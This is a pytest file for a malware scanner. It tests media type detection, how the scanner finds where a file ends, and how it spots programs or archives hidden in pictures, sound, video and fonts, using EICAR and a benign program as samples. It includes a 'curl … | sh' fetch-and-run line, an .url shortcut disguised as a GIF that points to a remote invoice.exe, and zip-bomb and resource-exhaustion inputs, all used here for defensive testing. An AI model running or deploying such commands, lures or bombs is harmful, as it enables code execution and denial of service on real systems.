"""Pictures, sound, video and fonts: what kind they are, where they end, and the programs and
archives hidden in, after or as base64 text inside them. Every file is built here (see the media
builders in samples.py); the only "malware" is EICAR."""
import base64
import os
import struct
import time
import zlib

import pytest

from zscan import analysis, elf, media
from zscan.archives import Budget, Limits
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import (EICAR, benign_pe, box, build_asf, build_bmp, build_elf, build_flv, build_font, build_gif,
                     build_ico, build_jpeg, build_mkv, build_mp4, build_ogg, build_pfb, build_png, build_swf,
                     build_wav, id3_tag, make_zip, mp3_frames, png_chunk, riff)


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False), own_hashes=frozenset())


def scan(scanner, tmp_path, data, name="photo.jpg"):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def titles(rep):
    return {f.title: f for f in rep.findings}


def children(rep):
    return {c.path.split("!", 1)[1]: c for c in rep.children}


def looked(data):
    kind = analysis.detect_type(data)
    assert kind in media.TYPES, kind
    return media.Media(data, kind)


# ---------------------------------------------------------------- what kind it is

KINDS = [
    ("png", build_png()),
    ("jpeg", build_jpeg()),
    ("gif", build_gif()),
    ("bmp", build_bmp()),
    ("ico", build_ico()),
    ("webp", riff(b"WEBP", [(b"VP8 ", bytes(11))])),
    ("wav", build_wav()),
    ("wav", riff(b"WAVE", [(b"fmt ", bytes(16))], magic=b"RIFX")),
    ("wav", b"RF64\xff\xff\xff\xffWAVEds64" + struct.pack("<IQQQI", 28, 36, 0, 0, 0)),
    ("avi", riff(b"AVI ", [(b"LIST", bytes(20))])),
    ("ani", riff(b"ACON", [(b"anih", bytes(36))])),
    ("midi", riff(b"RMID", [(b"data", bytes(20))])),
    ("midi", b"MThd\0\0\0\x06\0\0\0\x01\0\x60MTrk\0\0\0\x04\0\xff\x2f\0"),
    ("tiff", b"II*\0\x08\0\0\0" + bytes(32)),
    ("tiff", b"MM\0*\0\0\0\x08" + bytes(32)),
    ("icns", b"icns\0\0\0\x18ic07\0\0\0\x10" + bytes(8)),
    ("psd", b"8BPS\0\1" + bytes(6) + bytes(20)),
    ("mp4", build_mp4()),
    ("mov", build_mp4(b"qt  ", (b"qt  ",))),
    ("mov", box(b"moov", bytes(16)) + box(b"mdat", bytes(16))),
    ("heic", build_mp4(b"heic", (b"mif1", b"heic"))),
    ("heic", build_mp4(b"mif1", (b"mif1", b"heic"))),
    ("avif", build_mp4(b"avif", (b"avif", b"mif1"))),
    ("avif", build_mp4(b"mif1", (b"mif1", b"avif"))),
    ("m4a", build_mp4(b"M4A ", (b"M4A ", b"isom"))),
    ("cr3", build_mp4(b"crx ", (b"crx ", b"isom"))),
    ("jp2", b"\0\0\0\x0cjP  \r\n\x87\n" + box(b"ftyp", b"jp2 \0\0\0\0jp2 ")),
    ("jxl", b"\0\0\0\x0cJXL \r\n\x87\n" + box(b"ftyp", b"jxl \0\0\0\0jxl ")),
    ("jp2", b"\xff\x4f\xff\x51\0\x29" + bytes(40)),
    ("dds", b"DDS " + struct.pack("<I", 124) + bytes(124)),
    ("mkv", build_mkv(b"matroska")),
    ("webm", build_mkv(b"webm")),
    ("ogg", build_ogg()),
    ("flac", b"fLaC\0\0\0\x22" + bytes(34)),
    ("flac", id3_tag() + b"fLaC\0\0\0\x22" + bytes(34)),
    ("mp3", id3_tag() + mp3_frames()),
    ("mp3", mp3_frames()),
    ("aiff", b"FORM\0\0\0\x0cAIFFCOMM\0\0\0\0"),
    ("amr", b"#!AMR\n" + bytes(range(256))),
    ("wv", b"wvpk" + struct.pack("<IH", 100, 0x410) + bytes(30)),
    ("asf", build_asf()),
    ("flv", build_flv()),
    ("swf", build_swf(b"FWS")),
    ("swf", build_swf(b"CWS")),
    ("swf", build_swf(b"ZWS")),
    ("mpeg", b"\0\0\1\xba\x44\0\x04\0\x04\x01\x01\x89\xc3\xf8" + bytes(32)),
    ("mpeg", (b"\x47\x40\x00\x10" + bytes(184)) * 6),
    ("mpeg", (bytes(4) + b"\x47\x40\x00\x10" + bytes(184)) * 6),
    ("ttf", build_font()),
    ("otf", build_font(b"OTTO")),
    ("ttc", b"ttcf\0\1\0\0\0\0\0\1\0\0\0\x10" + build_font(base=16)),
    ("woff", b"wOFF\0\1\0\0\0\0\0\x40" + bytes(52)),
    ("woff2", b"wOF2OTTO\0\0\0\x40" + bytes(52)),
    ("pfb", build_pfb()),
]


@pytest.mark.parametrize("kind,data", KINDS, ids=[f"{k}-{i}" for i, (k, _) in enumerate(KINDS)])
def test_kind_is_recognised(kind, data):
    assert analysis.detect_type(data) == kind
    assert media.detect(data[:4096]) == kind


@pytest.mark.parametrize("data,kind", [
    (b"GIF89a, said the note. " * 20, "text"),                 # text that starts like a picture
    (b"FWS\n" + b"plain text\n" * 40, "text"),
    (b"#!AMR\ncurl http://example.com/x | sh\n", "script"),    # a script stays a script
    (b"\0\0\1\0\1\0" + os.urandom(200), "data"),               # an icon header pointing at nothing
    (b"\0\1\0\0\0\x05" + os.urandom(200), "data"),             # a font header with no font tables
    (b"\xff\xfe" + "UTF-16 text".encode("utf-16-le") * 30, "data"),
    (b"ftyp", "text"),
    (b"\x89PNG", "data"),
])
def test_lookalikes_are_not_media(data, kind):
    assert analysis.detect_type(data) == kind


# ---------------------------------------------------------------- where it ends

NO_END = ("tiff", "psd", "mp3", "flac", "amr", "mpeg", "dds", "wv")
ENDS = [d for k, d in KINDS if k not in NO_END and not d.startswith(b"\xff\x4f")]


@pytest.mark.parametrize("data", ENDS, ids=[analysis.detect_type(d) for d in ENDS])
def test_end_is_found(data):
    kind = analysis.detect_type(data)
    end = media.media_end(data, kind)
    assert end is not None and len(data) - 4 <= end <= len(data)     # a font's last table may be unpadded
    tail = os.urandom(200)
    assert media.media_end(data + tail, kind) == end


@pytest.mark.parametrize("kind,data", [k for k in KINDS if k[0] in NO_END and k[0] != "mpeg"])
def test_formats_without_an_end_say_so(kind, data):
    assert media.media_end(data + b"MZ" * 100, kind) is None


def test_jpeg_end_skips_thumbnails_and_scans():
    """An EXIF thumbnail has its own start and end markers, and a progressive picture has many scans
    with stuffed 0xFF bytes and restart markers in them: the end is the outer end marker."""
    thumb = build_jpeg()
    data = build_jpeg(exif=thumb, comment=b"\xff\xd9 not the end", scans=4)
    assert media.media_end(data + b"after", "jpeg") == len(data)


def test_a_big_flash_file_ends_where_its_data_does():
    """Python 3.10 still gives what follows compressed data as "unconsumed" when it has ended."""
    data = b"CWS\x0a" + struct.pack("<I", 8 + (3 << 20)) + zlib.compress(bytes(3 << 20))
    for after in (b"", b"x" * 50, bytes(5 << 20)):
        assert media.media_end(data + after, "swf") == len(data)


def test_truncated_files_have_no_known_end():
    for kind, data in [("png", build_png()[:-12]), ("jpeg", build_jpeg()[:-2]), ("gif", build_gif()[:-1]),
                       ("wav", build_wav()[:-10]), ("mp4", build_mp4()[:-10]), ("ogg", build_ogg()[:-5])]:
        assert media.media_end(data, kind) is None, kind


def test_pictures_appended_to_pictures_are_followed():
    """Phones store a gain map (a second JPEG) or a motion photo (an MP4) after the picture."""
    data = build_jpeg() + build_jpeg() + build_mp4()
    assert media.media_end(data, "jpeg") == len(data)
    assert media.media_end(data + benign_pe(), "jpeg") == len(data)


# ---------------------------------------------------------------- what it hides

def test_program_after_a_picture(scanner, tmp_path):
    pe = benign_pe()
    rep = scan(scanner, tmp_path, build_png() + pe, "photo.png")
    assert rep.file_type == "png"
    f = titles(rep)["Program hidden after the end of the picture"]
    assert f.severity == 3 and "a Windows program" in f.detail
    member = children(rep)["after-end-of-file.exe"]
    assert member.file_type == "pe" and member.size == len(pe)
    assert rep.verdict == "suspicious"


def test_archive_after_a_picture_is_opened(scanner, tmp_path):
    rep = scan(scanner, tmp_path, build_jpeg() + make_zip({"readme.txt": EICAR}))
    assert titles(rep)["Archive hidden after the end of the picture"].severity == 3
    assert children(rep)["after-end-of-file.zip"].verdict == "malicious"
    assert rep.verdict == "malicious"


def test_program_after_a_gain_map_and_a_motion_photo(scanner, tmp_path):
    rep = scan(scanner, tmp_path, build_jpeg() + build_jpeg() + build_mp4() + benign_pe())
    assert "Program hidden after the end of the picture" in titles(rep)
    assert list(children(rep)) == ["after-end-of-file.exe"]


@pytest.mark.parametrize("data,name,noun", [
    (build_wav(), "sound.wav", "sound file"), (build_mp4(), "clip.mp4", "video"), (build_font(), "font.ttf", "font"),
    (build_swf(), "movie.swf", "Flash file"), (build_gif(), "anim.gif", "picture"),
])
def test_each_kind_names_itself(scanner, tmp_path, data, name, noun):
    rep = scan(scanner, tmp_path, data + bytes(16) + benign_pe(), name)
    assert f"Program hidden after the end of the {noun}" in titles(rep)


def test_phone_photos_are_clean(scanner, tmp_path):
    """A motion photo, a gain map and the extra data some phones write after the picture (a marker,
    then a video and their own trailer) are not hiding anything."""
    trailer = b"MotionPhoto_Data" + build_mp4(mdat=os.urandom(6000)) + b"SEFH" + os.urandom(300) + b"SEFT"
    for data in (build_jpeg() + build_mp4(mdat=os.urandom(6000)), build_jpeg() + build_jpeg(),
                 build_jpeg() + trailer, build_png() + bytes(500), build_jpeg() + b"\xff" * 300):
        rep = scan(scanner, tmp_path, data)
        assert rep.findings == [] and rep.children == [] and rep.verdict == "clean"


def test_text_after_a_picture_is_scanned_as_text(scanner, tmp_path):
    rep = scan(scanner, tmp_path, build_jpeg() + b"<?php echo 'hello from the end of a picture'; ?>\n" * 3)
    member = children(rep)["after-end-of-file.txt"]
    assert member.file_type == "text"
    assert not any(f.source == media.SOURCE for f in rep.findings)


def test_program_inside_a_picture(scanner, tmp_path):
    pe = benign_pe()
    data = build_png(chunks=[(b"prVt", pe)])
    rep = scan(scanner, tmp_path, data, "photo.png")
    at = data.index(pe)
    f = titles(rep)["Program hidden inside the picture"]
    assert f"at byte {at:,}" in f.detail
    member = children(rep)[f"program-at-{at}.exe"]
    assert member.file_type == "pe" and member.size == len(pe)


def test_program_inside_a_sound_without_a_known_end(scanner, tmp_path):
    rep = scan(scanner, tmp_path, id3_tag() + mp3_frames() + benign_pe() + mp3_frames(), "song.mp3")
    assert "Program hidden inside the sound file" in titles(rep)


def test_two_hidden_programs_count_once(scanner, tmp_path):
    data = build_png(chunks=[(b"prVt", benign_pe()), (b"prVu", benign_pe())]) + benign_pe()
    rep = scan(scanner, tmp_path, data, "photo.png")
    hiding = [f for f in rep.findings if f.group == media.HIDING]
    assert len(hiding) == 3 and len(rep.children) == 3
    assert rep.score == 15


def test_base64_program_after_a_picture(scanner, tmp_path):
    """The way current loaders do it: base64 text between markers after the end of the picture."""
    pe = benign_pe()
    data = build_jpeg() + b"<<BASE64_START>>" + base64.b64encode(pe) + b"<<BASE64_END>>"
    rep = scan(scanner, tmp_path, data)
    f = titles(rep)["Program hidden in the picture as base64 text"]
    assert f.severity == 4 and "backwards" not in f.detail
    member = [c for name, c in children(rep).items() if name.startswith("base64-at-")]
    assert len(member) == 1 and member[0].file_type == "pe" and member[0].size == len(pe)
    assert rep.verdict == "suspicious"


def test_base64_program_written_backwards_with_line_breaks(scanner, tmp_path):
    text = base64.encodebytes(benign_pe())[::-1]
    rep = scan(scanner, tmp_path, build_png(chunks=[(b"tEXt", b"Comment\0IN-" + text + b"-in1")]), "x.png")
    f = titles(rep)["Program hidden in the picture as base64 text"]
    assert "written backwards" in f.detail
    assert [c.file_type for c in rep.children] == ["pe"]


def test_base64_archive_in_a_jpeg_comment(scanner, tmp_path):
    archive = make_zip({"a.txt": EICAR})
    assert len(base64.b64encode(archive)) < 256
    rep = scan(scanner, tmp_path, build_jpeg(comment=base64.b64encode(archive)))
    assert titles(rep)["Archive hidden in the picture as base64 text"].severity == 3
    assert rep.verdict == "malicious"


def test_base64_pictures_in_metadata_are_not_programs(scanner, tmp_path):
    """Photo editors keep a base64 thumbnail in the XMP metadata."""
    xmp = b"<xmpGImg:image>" + base64.b64encode(build_jpeg() * 20) + b"</xmpGImg:image>"
    rep = scan(scanner, tmp_path, build_jpeg(exif=xmp))
    assert not any(f.source == media.SOURCE for f in rep.findings)
    assert rep.children == [] and rep.verdict == "clean"


def test_media_files_get_no_entropy_warning(scanner, tmp_path):
    noise = os.urandom(64 * 1024)
    rep = scan(scanner, tmp_path, build_png(chunks=[(b"zzZz", noise)]), "photo.png")
    assert rep.entropy > 7.5 and "Very high file entropy" not in titles(rep)
    rep = scan(scanner, tmp_path, noise, "blob.bin")
    assert rep.file_type == "data" and "Very high file entropy" in titles(rep)


def test_shortcut_checks_still_run_on_a_picture(scanner, tmp_path):
    """Windows reads an .url file however it starts, so one dressed as a GIF must still be checked."""
    gif = b"GIF89a" + struct.pack("<HHBBB", 0x101, 0x101, 0x80, 1, 1) + b"\x01\x01\x01\xff\xff\xff"
    data = gif + b"\r\n[InternetShortcut]\r\nURL=file://203.0.113.9/share/invoice.exe\r\n"
    rep = scan(scanner, tmp_path, data, "invoice.url")
    assert rep.file_type == "gif"
    assert any(f.source == "shellfile" and f.severity >= 3 for f in rep.findings), rep.findings


def test_no_unpack_leaves_media_alone(tmp_path):
    plain = Scanner(YaraEngine(community=False), own_hashes=frozenset(), unpack=False)
    rep = scan(plain, tmp_path, build_png() + benign_pe(), "photo.png")
    assert rep.file_type == "png" and rep.children == [] and rep.findings == []


def test_member_budget_is_respected():
    look = looked(build_png() + benign_pe())
    members = list(look.members(Budget(Limits(max_member_bytes=100))))
    assert members[0].data is None and "too large" in members[0].note


# ---------------------------------------------------------------- compressed debug information

def test_compressed_debug_info_is_not_packing(scanner, tmp_path):
    noise = os.urandom(64 * 1024)
    debug = build_elf(extra=[(b".debug_info", 1, elf.SHF_COMPRESSED, noise)])
    assert analysis.shannon_entropy(debug) > 7.5 and elf.entropy(debug) < 7.0
    rep = scan(scanner, tmp_path, debug, "libdemo.so")
    assert "Very high file entropy" not in titles(rep)
    # The same bytes in a section the program loads still count.
    loaded = build_elf(extra=[(b".rodata", 1, elf.SHF_ALLOC | elf.SHF_COMPRESSED, noise)])
    assert "Very high file entropy" in titles(scan(scanner, tmp_path, loaded, "libdemo.so"))


# ---------------------------------------------------------------- hostile files

@pytest.mark.parametrize("data", [
    b"\xff\xd8\xff\xe0\x00\x10" + bytes(14) + b"\xff" * (8 << 20),                       # endless fill bytes
    b"\xff\xd8" + b"\xff\xfe\x00\x02" * (1 << 20),                                        # a million empty segments
    build_gif()[:-1] + b"\x21\xfe" + b"\x01\x00" * (2 << 20),                            # endless sub-blocks
    build_png()[:-12] + png_chunk(b"teXt", b"") * (1 << 20),                              # a million chunks
    box(b"ftyp", b"isom\0\0\0\0isom") + box(b"free") * (1 << 20),                        # a million boxes
    b"OggS\0\0" + bytes(21) + b"\0" + (b"OggS\0\0" + bytes(21) + b"\0") * (1 << 20),     # empty pages
    build_png(chunks=[(b"prVt", (b"MZ" + bytes(60) + b"\0\0") * (1 << 17))]),            # decoy MZ headers
    build_jpeg() + (b"TVqQ" + b"A" * 300 + b" ") * 40_000,                                # decoy base64 programs
    b"CWS\x0a" + struct.pack("<I", 400 << 20) + zlib.compress(bytes(400 << 20), 9),     # a Flash zip bomb
], ids=["jpeg-fill", "jpeg-segments", "gif-blocks", "png-chunks", "mp4-boxes", "ogg-pages", "mz-decoys",
        "base64-decoys", "swf-bomb"])
def test_hostile_media_files_are_quick(data):
    kind = analysis.detect_type(data)
    assert kind in media.TYPES
    start = time.process_time()
    look = media.Media(data, kind)
    list(look.members(Budget(Limits())))
    assert time.process_time() - start < 3
